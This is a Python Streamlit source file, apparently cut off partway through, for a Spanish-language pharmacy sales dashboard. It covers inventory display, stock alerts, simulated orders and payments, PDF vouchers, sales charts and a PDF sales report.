import os
from dotenv import load_dotenv
import streamlit as st
import pandas as pd
import matplotlib.pyplot as plt
from datetime import datetime, timedelta
from db import (
    get_connection, get_medicamentos_activos, get_medicamentos_by_ids,
    find_or_create_cliente, crear_pedido_completo, completar_pedido,
    get_alertas_stock, get_ventas_diarias, get_medicamentos_top,
    get_estadisticas_generales, get_historial_stock, get_pedido_con_items,
    crear_voucher, registrar_notificacion, verificar_stock_disponible
)
from utils import generar_voucher_pdf, guardar_archivo_bytes

load_dotenv()

# Configuración de la página con tema personalizado
st.set_page_config(
    page_title="Farmacia Digital - Sistema de Ventas",
    page_icon="💊",
    layout="wide",
    initial_sidebar_state="expanded"
)

# CSS personalizado para mejorar la interfaz
st.markdown("""
    <style>
    /* Estilos generales */
    .main {
        padding: 2rem;
    }
    
    /* Título principal */
    .title-container {
        background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        padding: 2rem;
        border-radius: 10px;
        margin-bottom: 2rem;
        box-shadow: 0 4px 6px rgba(0,0,0,0.1);
    }
    
    .main-title {
        color: white;
        font-size: 2.5rem;
        font-weight: 700;
        margin: 0;
        text-align: center;
    }
    
    .subtitle {
        color: #f0f0f0;
        font-size: 1.1rem;
        text-align: center;
        margin-top: 0.5rem;
    }
    
    /* Tarjetas de métricas */
    .metric-card {
        background: white;
        padding: 1.5rem;
        border-radius: 10px;
        box-shadow: 0 2px 4px rgba(0,0,0,0.1);
        border-left: 4px solid #667eea;
        margin-bottom: 1rem;
    }
    
    /* Tabla de inventario */
    .dataframe {
        border-radius: 10px;
        overflow: hidden;
    }
    
    /* Botones personalizados */
    .stButton>button {
        background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        color: white;
        border: none;
        padding: 0.5rem 2rem;
        border-radius: 5px;
        font-weight: 600;
        transition: all 0.3s;
    }
    
    .stButton>button:hover {
        transform: translateY(-2px);
        box-shadow: 0 4px 8px rgba(0,0,0,0.2);
    }
    
    /* Sidebar */
    .css-1d391kg {
        background-color: #f8f9fa;
    }
    
    /* Alertas */
    .success-box {
        background-color: #d4edda;
        border-left: 4px solid #28a745;
        padding: 1rem;
        border-radius: 5px;
        margin: 1rem 0;
    }
    
    .warning-box {
        background-color: #fff3cd;
        border-left: 4px solid #ffc107;
        padding: 1rem;
        border-radius: 5px;
        margin: 1rem 0;
    }
    
    .error-box {
        background-color: #f8d7da;
        border-left: 4px solid #dc3545;
        padding: 1rem;
        border-radius: 5px;
        margin: 1rem 0;
    }
    
    /* Sección de header */
    .header-stats {
        display: flex;
        justify-content: space-around;
        margin: 2rem 0;
    }
    </style>
""", unsafe_allow_html=True)

# Header principal con diseño mejorado
st.markdown("""
    <div class="title-container">
        <h1 class="main-title">💊 Farmacia Digital</h1>
        <p class="subtitle">Sistema Inteligente de Gestión de Ventas y Pedidos</p>
    </div>
""", unsafe_allow_html=True)

# Conexión y lista de medicamentos
@st.cache_data(ttl=60)
def cargar_medicamentos():
    try:
        meds = get_medicamentos_activos()
        return pd.DataFrame(meds)
    except Exception as e:
        st.error(f"Error al cargar medicamentos: {e}")
        return pd.DataFrame()

@st.cache_data(ttl=60)
def cargar_estadisticas():
    try:
        return get_estadisticas_generales()
    except Exception as e:
        st.error(f"Error al cargar estadísticas: {e}")
        return {}

try:
    meds = cargar_medicamentos()
    stats = cargar_estadisticas()
    
    if meds.empty:
        st.warning("⚠️ No hay medicamentos en el catálogo")
        st.stop()
    
    # Métricas principales en cards
    col1, col2, col3, col4 = st.columns(4)
    
    with col1:
        st.markdown("""
            <div class="metric-card">
                <h3 style="color: #667eea; margin: 0;">📦 Productos</h3>
                <h2 style="margin: 0.5rem 0;">{}</h2>
                <p style="color: #666; margin: 0;">Total en catálogo</p>
            </div>
        """.format(stats.get('total_medicamentos', 0)), unsafe_allow_html=True)
    
    with col2:
        total_stock = meds['stock'].sum() if 'stock' in meds.columns else 0
        st.markdown("""
            <div class="metric-card">
                <h3 style="color: #28a745; margin: 0;">📊 Stock Total</h3>
                <h2 style="margin: 0.5rem 0;">{}</h2>
                <p style="color: #666; margin: 0;">Unidades disponibles</p>
            </div>
        """.format(total_stock), unsafe_allow_html=True)
    
    with col3:
        st.markdown("""
            <div class="metric-card">
                <h3 style="color: #ffc107; margin: 0;">💰 Ventas Totales</h3>
                <h2 style="margin: 0.5rem 0;">${:.2f}</h2>
                <p style="color: #666; margin: 0;">Pedidos completados</p>
            </div>
        """.format(stats.get('venta_total', 0)), unsafe_allow_html=True)
    
    with col4:
        alertas = stats.get('alertas_stock', 0)
        color = "#dc3545" if alertas > 0 else "#28a745"
        st.markdown("""
            <div class="metric-card">
                <h3 style="color: {}; margin: 0;">⚠️ Alertas Stock</h3>
                <h2 style="margin: 0.5rem 0;">{}</h2>
                <p style="color: #666; margin: 0;">Productos críticos</p>
            </div>
        """.format(color, alertas), unsafe_allow_html=True)
    
    st.markdown("<br>", unsafe_allow_html=True)
    
    # Inventario de medicamentos con diseño mejorado
    st.markdown("### 📋 Inventario de Medicamentos")
    
    # Formatear el DataFrame para mejor visualización
    meds_display = meds.copy()
    meds_display['precio'] = meds_display['precio'].apply(lambda x: f"${x:.2f}")
    meds_display['stock'] = meds_display['stock'].apply(lambda x: f"{x} unid.")
    
    # Agregar indicador de stock
    def stock_indicator(row):
        stock_num = int(row['stock'].split()[0])
        if stock_num == 0:
            return "🔴 Agotado"
        elif stock_num < 50:
            return "🟡 Bajo"
        else:
            return "🟢 Normal"
    
    meds_display['estado'] = meds_display.apply(stock_indicator, axis=1)
    meds_display = meds_display[['nombre', 'categoria', 'descripcion', 'precio', 'stock', 'estado']]
    meds_display.columns = ['Nombre', 'Categoría', 'Descripción', 'Precio', 'Stock', 'Estado']
    
    st.dataframe(
        meds_display,
        use_container_width=True,
        hide_index=True,
        column_config={
            "Nombre": st.column_config.TextColumn("Nombre", width="medium"),
            "Categoría": st.column_config.TextColumn("Categoría", width="small"),
            "Descripción": st.column_config.TextColumn("Descripción", width="large"),
            "Precio": st.column_config.TextColumn("Precio", width="small"),
            "Stock": st.column_config.TextColumn("Stock", width="small"),
            "Estado": st.column_config.TextColumn("Estado", width="small"),
        }
    )
    
    # Mostrar alertas de stock si existen
    try:
        alertas_stock = get_alertas_stock()
        if alertas_stock:
            st.markdown("### ⚠️ Alertas de Stock")
            df_alertas = pd.DataFrame(alertas_stock)
            
            for _, alerta in df_alertas.iterrows():
                nivel = alerta['nivel_alerta']
                color = "#dc3545" if nivel == "CRÍTICO" else "#ffc107" if nivel == "BAJO" else "#ff9800"
                
                st.markdown(f"""
                    <div style="background-color: {color}22; border-left: 4px solid {color}; 
                                padding: 0.5rem 1rem; border-radius: 5px; margin-bottom: 0.5rem;">
                        <strong>{nivel}</strong>: {alerta['nombre']} - 
                        Stock actual: {alerta['stock']} (Mínimo: {alerta['stock_minimo']})
                    </div>
                """, unsafe_allow_html=True)
    except Exception as e:
        pass
    
except Exception as e:
    st.error(f"⚠️ Error al cargar medicamentos: {e}")
    st.info("💡 Asegúrate de haber ejecutado `python setup_database.py` primero")
    st.stop()

st.markdown("---")

# Sidebar mejorado para simulación de pedidos
st.sidebar.markdown("""
    <div style="background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); padding: 1.5rem; border-radius: 10px; margin-bottom: 1rem;">
        <h2 style="color: white; margin: 0; text-align: center;">📱 Nuevo Pedido</h2>
        <p style="color: #f0f0f0; text-align: center; margin: 0.5rem 0 0 0; font-size: 0.9rem;">Simular pedido desde móvil</p>
    </div>
""", unsafe_allow_html=True)

st.sidebar.markdown("#### 👤 Datos del Cliente")
nombre = st.sidebar.text_input("Nombre completo", placeholder="Ej: Juan Pérez")
telefono = st.sidebar.text_input("Teléfono", placeholder="+51999888777")
direccion = st.sidebar.text_area("Dirección de entrega", placeholder="Av. Principal 123, Lima")

st.sidebar.markdown("#### 🛒 Items del Pedido")
st.sidebar.info("💡 Selecciona medicamentos por ID o nombre")

# Selector de medicamentos
medicamentos_options = {f"{m['id']} - {m['nombre']}": m['id'] for _, m in meds.iterrows()}
medicamento_seleccionado = st.sidebar.selectbox(
    "Medicamento",
    options=list(medicamentos_options.keys())
)
cantidad = st.sidebar.number_input("Cantidad", min_value=1, max_value=100, value=1)

# Lista temporal de items
if 'items_pedido' not in st.session_state:
    st.session_state.items_pedido = []

if st.sidebar.button("➕ Agregar al Pedido"):
    med_id = medicamentos_options[medicamento_seleccionado]
    st.session_state.items_pedido.append({
        'medicamento_id': med_id,
        'cantidad': cantidad
    })
    st.sidebar.success("✅ Item agregado")

# Mostrar items en el carrito
if st.session_state.items_pedido:
    st.sidebar.markdown("---")
    st.sidebar.markdown("### 🛒 Carrito")
    
    for idx, item in enumerate(st.session_state.items_pedido):
        med_info = meds[meds['id'] == item['medicamento_id']].iloc[0]
        st.sidebar.markdown(f"""
            <div style="background: #f8f9fa; padding: 0.5rem; border-radius: 5px; margin-bottom: 0.5rem;">
                <strong>{med_info['nombre']}</strong><br>
                <small>{item['cantidad']} x ${med_info['precio']:.2f}</small>
            </div>
        """, unsafe_allow_html=True)
    
    if st.sidebar.button("🗑️ Limpiar Carrito"):
        st.session_state.items_pedido = []
        st.rerun()

if st.sidebar.button("🚀 Enviar Pedido", use_container_width=True):
    if not nombre or not telefono or not direccion:
        st.sidebar.error("⚠️ Por favor completa todos los campos del cliente")
    elif not st.session_state.items_pedido:
        st.sidebar.error("⚠️ Agrega al menos un medicamento al carrito")
    else:
        with st.spinner('🔄 Procesando pedido...'):
            try:
                # 1. Buscar o crear cliente
                cliente = find_or_create_cliente(telefono, nombre, direccion)
                st.sidebar.success(f"✅ Cliente: {cliente['nombre']}")
                
                # 2. Obtener medicamentos y verificar stock
                med_ids = [item['medicamento_id'] for item in st.session_state.items_pedido]
                meds_found = get_medicamentos_by_ids(med_ids)
                
                # 3. Preparar items y calcular total
                items_pedido = []
                total = 0
                error_stock = False
                proforma_items = []
                
                for item in st.session_state.items_pedido:
                    med = next((m for m in meds_found if m['id'] == item['medicamento_id']), None)
                    
                    if not med:
                        st.sidebar.error(f"❌ Medicamento ID {item['medicamento_id']} no encontrado")
                        error_stock = True
                        break
                    
                    # Verificar stock
                    if not verificar_stock_disponible(med['id'], item['cantidad']):
                        st.sidebar.error(f"⚠️ Stock insuficiente para {med['nombre']}")
                        error_stock = True
                        break
                    
                    precio_unitario = float(med['precio'])
                    subtotal = precio_unitario * item['cantidad']
                    total += subtotal
                    
                    items_pedido.append({
                        'medicamento_id': med['id'],
                        'cantidad': item['cantidad'],
                        'precio_unitario': precio_unitario
                    })
                    
                    proforma_items.append({
                        'nombre': med['nombre'],
                        'cantidad': item['cantidad'],
                        'precio_unitario': precio_unitario,
                        'subtotal': subtotal
                    })
                
                if not error_stock:
                    # Mostrar proforma
                    st.sidebar.markdown("---")
                    st.sidebar.markdown("### 📄 Proforma")
                    
                    for item in proforma_items:
                        st.sidebar.markdown(f"""
                            <div style="background: #f8f9fa; padding: 0.5rem; border-radius: 5px; margin-bottom: 0.5rem;">
                                <strong>{item['nombre']}</strong><br>
                                <small>{item['cantidad']} x ${item['precio_unitario']:.2f} = ${item['subtotal']:.2f}</small>
                            </div>
                        """, unsafe_allow_html=True)
                    
                    st.sidebar.markdown(f"""
                        <div style="background: linear-gradient(135deg, #28a745 0%, #20c997 100%); 
                                    color: white; padding: 1rem; border-radius: 5px; text-align: center; 
                                    font-size: 1.2rem; font-weight: bold;">
                            💵 Total: ${total:.2f}
                        </div>
                    """, unsafe_allow_html=True)
                    
                    st.sidebar.markdown("<br>", unsafe_allow_html=True)
                    
                    if st.sidebar.button('💳 Confirmar y Pagar', use_container_width=True, type="primary"):
                        try:
                            with st.spinner('💳 Procesando pago...'):
                                # Crear pedido (trigger actualizará stock automáticamente)
                                id_transaccion = f"PAY-{datetime.now().strftime('%Y%m%d%H%M%S')}"
                                
                                st.sidebar.info(f"🔄 Creando pedido para cliente ID: {cliente['id']}")
                                
                                pedido = crear_pedido_completo(
                                    cliente_id=cliente['id'],
                                    items=items_pedido,
                                    total=total,
                                    direccion_entrega=direccion,
                                    metodo_pago='paypal',
                                    id_transaccion=id_transaccion
                                )
                                
                                st.sidebar.info(f"✅ Pedido #{pedido['id']} creado")
                                
                                # Completar pedido
                                completar_pedido(pedido['id'])
                                st.sidebar.info(f"✅ Pedido completado")
                                
                                # Generar voucher
                                voucher_id = f"VOUCHER-{pedido['id']}-{datetime.now().strftime('%Y%m%d')}"
                                codigo_qr = f"pedido:{pedido['id']};monto:{total:.2f};fecha:{datetime.now().isoformat()}"
                                
                                pdf_bytes = generar_voucher_pdf(pedido, cliente, proforma_items, total)
                                path = os.path.join(os.getcwd(), f"voucher_pedido_{pedido['id']}.pdf")
                                guardar_archivo_bytes(path, pdf_bytes)
                                
                                st.sidebar.info(f"✅ Voucher generado")
                                
                                # Registrar voucher en BD
                                crear_voucher(pedido['id'], voucher_id, codigo_qr, path)
                                
                                # Registrar notificación
                                registrar_notificacion(
                                    pedido_id=pedido['id'],
                                    cliente_id=cliente['id'],
                                    tipo='voucher',
                                    canal='whatsapp',
                                    mensaje=f"Voucher de pedido #{pedido['id']} por ${total:.2f}",
                                    estado='pendiente'
                                )
                                
                                st.sidebar.success("✅ ¡Pago registrado exitosamente!")
                                st.sidebar.success(f"📄 Voucher: voucher_pedido_{pedido['id']}.pdf")
                                st.sidebar.info(f"📦 Pedido #{pedido['id']} - Entrega estimada: 48 horas")
                                st.sidebar.balloons()
                                
                                # Limpiar carrito
                                st.session_state.items_pedido = []
                                
                                # Recargar datos
                                st.cache_data.clear()
                                st.rerun()
                        except Exception as e:
                            st.sidebar.error(f"❌ Error al procesar pedido: {str(e)}")
                            import traceback
                            st.sidebar.code(traceback.format_exc(), language="python")
            except Exception as e:
                st.sidebar.error(f"❌ Error general: {str(e)}")
                import traceback
                st.sidebar.code(traceback.format_exc(), language="python")

# Mostrar ventas con diseño mejorado
st.markdown("---")
st.markdown("### 📊 Registro de Pedidos")

try:
    with get_connection() as conn:
        df_pedidos = pd.read_sql(
            """SELECT p.id, p.fecha_pedido, p.estado, p.total, p.metodo_pago,
                      c.nombre as cliente_nombre, c.telefono
               FROM pedidos p 
               JOIN clientes c ON p.cliente_id = c.id
               ORDER BY p.fecha_pedido DESC
               LIMIT 50""", 
            conn
        )
    
    if not df_pedidos.empty:
        # Métricas de pedidos
        col1, col2, col3, col4 = st.columns(4)
        
        completados = df_pedidos[df_pedidos['estado'] == 'completado']
        
        with col1:
            total_pedidos = len(df_pedidos)
            st.metric(
                label="📦 Total Pedidos",
                value=total_pedidos,
                delta=f"{len(completados)} completados"
            )
        
        with col2:
            if not completados.empty:
                total_ventas = completados['total'].sum()
                st.metric(
                    label="💰 Ventas Totales",
                    value=f"${total_ventas:.2f}",
                    delta=f"{len(completados)} transacciones"
                )
            else:
                st.metric(label="💰 Ventas Totales", value="$0.00")
        
        with col3:
            if not completados.empty:
                promedio_venta = completados['total'].mean()
                st.metric(
                    label="📈 Ticket Promedio",
                    value=f"${promedio_venta:.2f}",
                    delta="Promedio"
                )
            else:
                st.metric(label="📈 Ticket Promedio", value="$0.00")
        
        with col4:
            if len(df_pedidos) > 0:
                ultimo_pedido = df_pedidos.iloc[0]['total']
                estado = df_pedidos.iloc[0]['estado']
                st.metric(
                    label="🎯 Último Pedido",
                    value=f"${ultimo_pedido:.2f}",
                    delta=estado
                )
        
        st.markdown("<br>", unsafe_allow_html=True)
        
        # Tabla de pedidos formateada
        df_pedidos_display = df_pedidos.copy()
        df_pedidos_display['fecha_pedido'] = pd.to_datetime(df_pedidos_display['fecha_pedido']).dt.strftime('%d/%m/%Y %H:%M')
        df_pedidos_display['total'] = df_pedidos_display['total'].apply(lambda x: f"${x:.2f}")
        
        # Indicador de estado con colores
        def estado_badge(estado):
            colors = {
                'pendiente': '🟡',
                'confirmado': '🔵',
                'en_proceso': '🟠',
                'completado': '🟢',
                'cancelado': '🔴',
                'reembolsado': '⚪'
            }
            return f"{colors.get(estado, '⚪')} {estado.capitalize()}"
        
        df_pedidos_display['estado'] = df_pedidos_display['estado'].apply(estado_badge)
        df_pedidos_display = df_pedidos_display[['id', 'fecha_pedido', 'cliente_nombre', 'total', 'estado', 'metodo_pago']]
        df_pedidos_display.columns = ['ID', 'Fecha', 'Cliente', 'Total', 'Estado', 'Método Pago']
        
        st.dataframe(
            df_pedidos_display,
            use_container_width=True,
            hide_index=True,
            column_config={
                "ID": st.column_config.NumberColumn("ID", width="small"),
                "Fecha": st.column_config.TextColumn("Fecha", width="medium"),
                "Cliente": st.column_config.TextColumn("Cliente", width="medium"),
                "Total": st.column_config.TextColumn("Total", width="small"),
                "Estado": st.column_config.TextColumn("Estado", width="medium"),
                "Método Pago": st.column_config.TextColumn("Método Pago", width="small"),
            }
        )
    else:
        st.info("📭 No hay pedidos registrados aún. ¡Crea tu primer pedido!")
        
except Exception as e:
    st.error(f"⚠️ Error al cargar pedidos: {e}")

# Gráficos con diseño mejorado
if not df_pedidos.empty and not completados.empty:
    st.markdown("---")
    st.markdown("### 📈 Análisis de Ventas")
    
    tab1, tab2, tab3 = st.tabs(["📊 Ventas por Día", "💹 Tendencias", "🏆 Top Medicamentos"])
    
    with tab1:
        col1, col2 = st.columns([2, 1])
        
        with col1:
            # Gráfico de barras por fecha (solo completados)
            df_comp = completados.copy()
            df_comp['fecha'] = pd.to_datetime(df_comp['fecha_pedido'])
            df_group = df_comp.groupby(df_comp['fecha'].dt.date)['total'].sum()
            
            fig, ax = plt.subplots(figsize=(10, 5))
            bars = ax.bar(range(len(df_group)), df_group.values, color='#667eea', alpha=0.8, edgecolor='#764ba2', linewidth=2)
            ax.set_xlabel('Fecha', fontsize=12, fontweight='bold')
            ax.set_ylabel('Monto Vendido ($)', fontsize=12, fontweight='bold')
            ax.set_title('Ventas Diarias', fontsize=14, fontweight='bold', pad=20)
            ax.set_xticks(range(len(df_group)))
            ax.set_xticklabels([d.strftime('%d/%m') for d in df_group.index], rotation=45, ha='right')
            ax.grid(axis='y', alpha=0.3, linestyle='--')
            ax.spines['top'].set_visible(False)
            ax.spines['right'].set_visible(False)
            
            # Agregar valores sobre las barras
            for i, bar in enumerate(bars):
                height = bar.get_height()
                ax.text(bar.get_x() + bar.get_width()/2., height,
                       f'${height:.2f}',
                       ha='center', va='bottom', fontsize=9, fontweight='bold')
            
            plt.tight_layout()
            st.pyplot(fig)
        
        with col2:
            st.markdown("#### 📊 Estadísticas")
            st.markdown(f"""
                <div class="metric-card">
                    <h4>Día con más ventas</h4>
                    <h3 style="color: #667eea;">{df_group.idxmax().strftime('%d/%m/%Y') if len(df_group) > 0 else 'N/A'}</h3>
                    <p>${df_group.max():.2f}</p>
                </div>
            """, unsafe_allow_html=True)
            
            st.markdown(f"""
                <div class="metric-card">
                    <h4>Promedio diario</h4>
                    <h3 style="color: #28a745;">${df_group.mean():.2f}</h3>
                    <p>Por día</p>
                </div>
            """, unsafe_allow_html=True)
            
            st.markdown(f"""
                <div class="metric-card">
                    <h4>Total general</h4>
                    <h3 style="color: #ffc107;">${df_group.sum():.2f}</h3>
                    <p>{len(completados)} transacciones</p>
                </div>
            """, unsafe_allow_html=True)
    
    with tab2:
        # Gráfico de línea de tendencia
        fig2, ax2 = plt.subplots(figsize=(12, 5))
        ax2.plot(range(len(df_group)), df_group.values, marker='o', linewidth=2.5, 
                markersize=8, color='#667eea', markerfacecolor='#764ba2', markeredgewidth=2, 
                markeredgecolor='white')
        ax2.fill_between(range(len(df_group)), df_group.values, alpha=0.3, color='#667eea')
        ax2.set_xlabel('Fecha', fontsize=12, fontweight='bold')
        ax2.set_ylabel('Monto Vendido ($)', fontsize=12, fontweight='bold')
        ax2.set_title('Tendencia de Ventas', fontsize=14, fontweight='bold', pad=20)
        ax2.set_xticks(range(len(df_group)))
        ax2.set_xticklabels([d.strftime('%d/%m') for d in df_group.index], rotation=45, ha='right')
        ax2.grid(True, alpha=0.3, linestyle='--')
        ax2.spines['top'].set_visible(False)
        ax2.spines['right'].set_visible(False)
        plt.tight_layout()
        st.pyplot(fig2)
    
    with tab3:
        # Top medicamentos
        try:
            top_meds = get_medicamentos_top(10)
            if top_meds:
                df_top = pd.DataFrame(top_meds)
                
                col1, col2 = st.columns([2, 1])
                
                with col1:
                    fig3, ax3 = plt.subplots(figsize=(10, 6))
                    ax3.barh(df_top['nombre'][:10], df_top['total_ventas'][:10], color='#667eea', alpha=0.8)
                    ax3.set_xlabel('Total Ventas ($)', fontsize=12, fontweight='bold')
                    ax3.set_title('Top 10 Medicamentos Más Vendidos', fontsize=14, fontweight='bold', pad=20)
                    ax3.grid(axis='x', alpha=0.3, linestyle='--')
                    ax3.spines['top'].set_visible(False)
                    ax3.spines['right'].set_visible(False)
                    plt.tight_layout()
                    st.pyplot(fig3)
                
                with col2:
                    st.markdown("#### 🏆 Ranking")
                    for idx, med in enumerate(df_top[:5].to_dict('records')):
                        st.markdown(f"""
                            <div class="metric-card">
                                <h4>#{idx+1} {med['nombre']}</h4>
                                <p>Vendidos: {med['cantidad_vendida']} unid.</p>
                                <p style="color: #28a745; font-weight: bold;">${med['total_ventas']:.2f}</p>
                            </div>
                        """, unsafe_allow_html=True)
        except Exception as e:
            st.info("No hay datos de medicamentos vendidos aún")

# Generar reporte PDF detallado con gráficos
st.markdown("---")
st.markdown("### 📄 Reportes Avanzados")

col1, col2 = st.columns(2)

with col1:
    if st.button('📊 Generar Reporte Completo PDF', use_container_width=True):
        if completados.empty:
            st.warning('⚠️ No hay ventas completadas para generar el reporte')
        else:
            with st.spinner('📄 Generando reporte detallado con gráficos...'):
                from reportlab.lib.pagesizes import letter, A4
                from reportlab.pdfgen import canvas as pdf_canvas
                from reportlab.lib import colors
                from reportlab.lib.units import inch
                from reportlab.platypus import Table, TableStyle, Paragraph, Image
                from reportlab.lib.styles import getSampleStyleSheet
                import io
                import matplotlib
                matplotlib.use('Agg')  # Backend sin GUI
                import matplotlib.pyplot as plt
                
                # Preparar datos
                total_ventas_reporte = completados['total'].sum()
                num_transacciones = len(completados)
                promedio_venta = completados['total'].mean()
                
                # Crear gráficos temporales
                temp_graficos = []
                
                # Gráfico 1: Ventas por día (barras)
                fig1, ax1 = plt.subplots(figsize=(6, 3))
                df_comp = completados.copy()
                df_comp['fecha'] = pd.to_datetime(df_comp['fecha_pedido'])
                df_group = df_comp.groupby(df_comp['fecha'].dt.date)['total'].sum()
                ax1.bar(range(len(df_group)), df_group.values, color='#667eea', alpha=0.8)
                ax1.set_xlabel('Fecha', fontsize=9)
                ax1.set_ylabel('Ventas ($)', fontsize=9)
                ax1.set_title('Ventas Diarias', fontsize=10, fontweight='bold')
                ax1.set_xticks(range(len(df_group)))
                ax1.set_xticklabels([d.strftime('%d/%m') for d in df_group.index], rotation=45, ha='right', fontsize=7)
                ax1.grid(axis='y', alpha=0.3)
                plt.tight_layout()
                img1_path = 'temp_grafico1.png'
                plt.savefig(img1_path, dpi=100, bbox_inches='tight')
                plt.close()
                temp_graficos.append(img1_path)
                
                # Gráfico 2: Top 5 medicamentos (horizontal)
                try:
                    top_meds = get_medicamentos_top(5)
                    if top_meds:
                        fig2, ax2 = plt.subplots(figsize=(6, 3))
                        df_top = pd.DataFrame(top_meds)
                        ax2.barh(df_top['nombre'][:5], df_top['total_ventas'][:5], color='#28a745', alpha=0.8)
                        ax2.set_xlabel('Total Ventas ($)', fontsize=9)
                        ax2.set_title('Top 5 Medicamentos Más Vendidos', fontsize=10, fontweight='bold')
                        ax2.grid(axis='x', alpha=0.3)
                        plt.tight_layout()
                        img2_path = 'temp_grafico2.png'
                        plt.savefig(img2_path, dpi=100, bbox_inches='tight')
                        plt.close()
                        temp_graficos.append(img2_path)
                except:
                    img2_path = None
                
                # Crear PDF
                buffer = io.BytesIO()
                c = pdf_canvas.Canvas(buffer, pagesize=letter)
                width, height = letter
                
                # ============= PÁGINA 1: PORTADA Y RESUMEN =============
                # Header con degradado simulado
                c.setFillColor(colors.HexColor('#667eea'))
                c.rect(0, height-120, width, 120, fill=True, stroke=False)
                
                # Logo/Título
                c.setFillColor(colors.white)
                c.setFont("Helvetica-Bold", 28)
                c.drawCentredString(width/2, height-60, "💊 Farmacia Digital")
                c.setFont("Helvetica-Bold", 16)
                c.drawCentredString(width/2, height-85, "Reporte Detallado de Ventas")
                c.setFont("Helvetica", 12)
                c.drawCentredString(width/2, height-105, f"Generado: {pd.Timestamp.now().strftime('%d de %B de %Y - %H:%M')}")
                
                # Resumen Ejecutivo
                y_pos = height - 160
                c.setFillColor(colors.black)
                c.setFont("Helvetica-Bold", 16)
                c.drawString(50, y_pos, "📊 Resumen Ejecutivo")
                
                y_pos -= 30
                # Caja de métricas principales
                box_height = 120
                c.setFillColor(colors.HexColor('#f8f9fa'))
                c.roundRect(50, y_pos-box_height, width-100, box_height, 10, fill=True, stroke=False)
                
                c.setFillColor(colors.HexColor('#667eea'))
                c.setFont("Helvetica-Bold", 14)
                c.drawString(70, y_pos-30, "💰 Total de Ventas")
                c.setFont("Helvetica-Bold", 24)
                c.setFillColor(colors.HexColor('#28a745'))
                c.drawString(70, y_pos-60, f"${total_ventas_reporte:,.2f}")
                
                c.setFillColor(colors.HexColor('#667eea'))
                c.setFont("Helvetica-Bold", 14)
                c.drawString(320, y_pos-30, "🛒 Transacciones")
                c.setFont("Helvetica-Bold", 24)
                c.setFillColor(colors.HexColor('#007bff'))
                c.drawString(320, y_pos-60, str(num_transacciones))
                
                c.setFillColor(colors.HexColor('#667eea'))
                c.setFont("Helvetica-Bold", 12)
                c.drawString(70, y_pos-90, f"📈 Ticket Promedio: ${promedio_venta:.2f}")
                c.drawString(320, y_pos-90, f"📅 Período: Últimos {len(df_group)} días")
                
                # Gráfico 1: Ventas Diarias
                y_pos -= box_height + 40
                c.setFillColor(colors.black)
                c.setFont("Helvetica-Bold", 14)
                c.drawString(50, y_pos, "📈 Evolución de Ventas Diarias")
                
                y_pos -= 200
                if os.path.exists(img1_path):
                    c.drawImage(img1_path, 50, y_pos, width=500, height=180, preserveAspectRatio=True, mask='auto')
                
                # ============= PÁGINA 2: GRÁFICOS Y TOP PRODUCTOS =============
                c.showPage()
                
                # Header página 2
                c.setFillColor(colors.HexColor('#667eea'))
                c.rect(0, height-60, width, 60, fill=True, stroke=False)
                c.setFillColor(colors.white)
                c.setFont("Helvetica-Bold", 18)
                c.drawCentredString(width/2, height-35, "Análisis de Productos")
                
                y_pos = height - 100
                
                # Gráfico 2: Top Medicamentos
                if img2_path and os.path.exists(img2_path):
                    c.setFillColor(colors.black)
                    c.setFont("Helvetica-Bold", 14)
                    c.drawString(50, y_pos, "🏆 Productos Más Vendidos")
                    
                    y_pos -= 200
                    c.drawImage(img2_path, 50, y_pos, width=500, height=180, preserveAspectRatio=True, mask='auto')
                    y_pos -= 40
                
                # ============= PÁGINA 3: DETALLE DE PEDIDOS =============
                c.showPage()
                
                # Header página 3
                c.setFillColor(colors.HexColor('#667eea'))
                c.rect(0, height-60, width, 60, fill=True, stroke=False)
                c.setFillColor(colors.white)
                c.setFont("Helvetica-Bold", 18)
                c.drawCentredString(width/2, height-35, "Detalle de Pedidos")
                
                y_pos = height - 100
                c.setFillColor(colors.black)
                c.setFont("Helvetica-Bold", 12)
                c.drawString(50, y_pos, f"Total de pedidos completados: {num_transacciones}")
                
                # Tabla de pedidos
                y_pos -= 30
                
                # Headers de tabla
                c.setFillColor(colors.HexColor('#667eea'))
                c.rect(50, y_pos-20, width-100, 25, fill=True, stroke=False)
                c.setFillColor(colors.white)
                c.setFont("Helvetica-Bold", 10)
                c.drawString(60, y_pos-15, "ID")
                c.drawString(100, y_pos-15, "Fecha")
                c.drawString(220, y_pos-15, "Cliente")
                c.drawString(380, y_pos-15, "Método")
                c.drawString(480, y_pos-15, "Total")
                
                y_pos -= 30
                c.setFillColor(colors.black)
                c.setFont("Helvetica", 9)
                
                row_count = 0
                for idx, row in completados.iterrows():
                    if y_pos < 80:
                        # Footer de página
                        c.setFont("Helvetica-Oblique", 8)
                        c.setFillColor(colors.gray)
                        c.drawCentredString(width/2, 40, f"Página {c.getPageNumber()} | Farmacia Digital | {pd.Timestamp.now().strftime('%d/%m/%Y')}")
                        
                        c.showPage()
                        
                        # Header en nueva página
                        c.setFillColor(colors.HexColor('#667eea'))
                        c.rect(0, height-60, width, 60, fill=True, stroke=False)
                        c.setFillColor(colors.white)
                        c.setFont("Helvetica-Bold", 18)
                        c.drawCentredString(width/2, height-35, "Detalle de Pedidos (continuación)")
                        
                        y_pos = height - 90
                        
                        # Re-dibujar headers
                        c.setFillColor(colors.HexColor('#667eea'))
                        c.rect(50, y_pos-20, width-100, 25, fill=True, stroke=False)
                        c.setFillColor(colors.white)
                        c.setFont("Helvetica-Bold", 10)
                        c.drawString(60, y_pos-15, "ID")
                        c.drawString(100, y_pos-15, "Fecha")
                        c.drawString(220, y_pos-15, "Cliente")
                        c.drawString(380, y_pos-15, "Método")
                        c.drawString(480, y_pos-15, "Total")
                        
                        y_pos -= 30
                        c.setFillColor(colors.black)
                        c.setFont("Helvetica", 9)
                    
                    # Fondo alternado para filas
                    if row_count % 2 == 0:
                        c.setFillColor(colors.HexColor('#f8f9fa'))
                        c.rect(50, y_pos-3, width-100, 15, fill=True, stroke=False)
                    
                    c.setFillColor(colors.black)
                    fecha_str = pd.to_datetime(row['fecha_pedido']).strftime('%d/%m/%Y %H:%M')
                    cliente_info = str(row.get('cliente_nombre', row.get('telefono', 'N/A')))[:20]
                    metodo = str(row.get('metodo_pago', 'N/A')).upper()
                    
                    c.drawString(60, y_pos, f"#{row['id']}")
                    c.drawString(100, y_pos, fecha_str)
                    c.drawString(220, y_pos, cliente_info)
                    c.drawString(380, y_pos, metodo)
